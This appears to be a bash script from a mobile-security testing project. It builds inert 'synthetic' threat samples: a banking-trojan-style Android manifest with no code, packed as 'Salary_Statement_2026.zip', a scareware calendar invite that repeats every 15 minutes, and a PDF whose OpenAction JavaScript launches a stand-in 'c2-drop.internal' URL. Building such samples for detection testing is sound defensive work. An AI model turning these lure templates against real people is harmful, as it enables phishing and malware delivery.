#!/usr/bin/env bash
set -euo pipefail

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "$SCRIPT_DIR"

echo "[*] Building safe synthetic artifacts..."

# 1. AndroidManifest.xml
cat << 'XML' > AndroidManifest.xml
<?xml version="1.0" encoding="utf-8"?>
<!-- Synthetic Benign Test APK: Simulates High-Risk Banking Trojan / Dropper Manifest -->
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    package="org.chille.synthetic.bankingtrojan"
    android:versionCode="1"
    android:versionName="1.0.0-synthetic">

    <!-- High Severity: SMS OTP Interception Cluster -->
    <uses-permission android:name="android.permission.RECEIVE_SMS" />
    <uses-permission android:name="android.permission.READ_SMS" />
    <uses-permission android:name="android.permission.SEND_SMS" />

    <!-- Critical Severity: Screen Scraping & Keystroke Logging -->
    <uses-permission android:name="android.permission.BIND_ACCESSIBILITY_SERVICE" />

    <!-- High Severity: Phishing Overlay Injection -->
    <uses-permission android:name="android.permission.SYSTEM_ALERT_WINDOW" />

    <!-- High Severity: Secondary Malware Dropper Capability -->
    <uses-permission android:name="android.permission.REQUEST_INSTALL_PACKAGES" />

    <application
        android:label="Synthetic Threat Asset"
        android:hasCode="false">
        <service
            android:name=".SyntheticAccessibilityService"
            android:permission="android.permission.BIND_ACCESSIBILITY_SERVICE"
            android:exported="true">
            <intent-filter>
                <action android:name="android.accessibilityservice.AccessibilityService" />
            </intent-filter>
        </service>
    </application>
</manifest>
XML

# 2. Compile Benign APK with authentic binary AndroidManifest.xml
AAPT_BIN="/home/john/Android/Sdk/build-tools/35.0.0/aapt"
ANDROID_JAR="/home/john/Android/Sdk/platforms/android-36/android.jar"

if [ -f "$AAPT_BIN" ] && [ -f "$ANDROID_JAR" ]; then
    echo "[*] Compiling synthetic APK using aapt..."
    rm -f synthetic_trojan.apk
    "$AAPT_BIN" package -F synthetic_trojan.apk -M AndroidManifest.xml -I "$ANDROID_JAR"
else
    echo "[!] aapt or android.jar not found at expected path, checking system PATH..."
    if command -v aapt &>/dev/null; then
        aapt package -F synthetic_trojan.apk -M AndroidManifest.xml -I "$ANDROID_JAR"
    else
        echo "[!] Fallback: packaging raw XML into APK zip structure"
        zip -q -0 synthetic_trojan.apk AndroidManifest.xml
    fi
fi

# 3. Password-protected zip archive with password "chille2026"
echo "[*] Creating password-protected zip file..."
rm -f Salary_Statement_2026.zip
zip -q -P chille2026 Salary_Statement_2026.zip synthetic_trojan.apk

# 4. High-frequency calendar spam .ics file
echo "[*] Creating synthetic invite_attack.ics..."
cat << 'ICS' > invite_attack.ics
BEGIN:VCALENDAR
VERSION:2.0
PRODID:-//Project Chille QA//Synthetic Calendar Spam//EN
METHOD:REQUEST
BEGIN:VEVENT
UID:synthetic-spam-001@chille-test.internal
DTSTAMP:20261117T120000Z
DTSTART:20261117T121500Z
DTEND:20261117T123000Z
RRULE:FREQ=MINUTELY;INTERVAL=15;COUNT=96
SUMMARY:CRITICAL VIRUS DETECTED! Your Phone is Compromised!
DESCRIPTION:Immediate action required. Tap link to install antivirus: https://c2-drop.internal/scenarios/drive-by
BEGIN:VALARM
TRIGGER:-PT1M
ACTION:DISPLAY
DESCRIPTION:SECURITY ALERT: Remove Trojan Immediately!
END:VALARM
END:VEVENT
END:VCALENDAR
ICS

# 5. Phishing / OpenAction PDF
echo "[*] Creating synthetic Invoice_Q4.pdf..."
cat << 'PDF' > Invoice_Q4.pdf
%PDF-1.7
1 0 obj << /Type /Catalog /Pages 2 0 R /OpenAction 3 0 R >> endobj
2 0 obj << /Type /Pages /Kids [4 0 R] /Count 1 >> endobj
3 0 obj << /Type /Action /S /JavaScript /JS (app.alert("Your software is outdated. Launching update..."); app.launchURL("https://c2-drop.internal/scenarios/drive-by", true);) >> endobj
4 0 obj << /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 5 0 R >> endobj
5 0 obj << /Length 44 >> stream
BT /F1 12 Tf 72 712 Td (Invoice Q4 - Overdue Notice) ET
endstream
endobj
xref
0 6
0000000000 65535 f 
0000000009 00000 n 
0000000074 00000 n 
0000000133 00000 n 
0000000287 00000 n 
0000000373 00000 n 
trailer << /Size 6 /Root 1 0 R >>
startxref
468
%%EOF
PDF

echo "[+] Artifacts built successfully in $SCRIPT_DIR:"
ls -lh
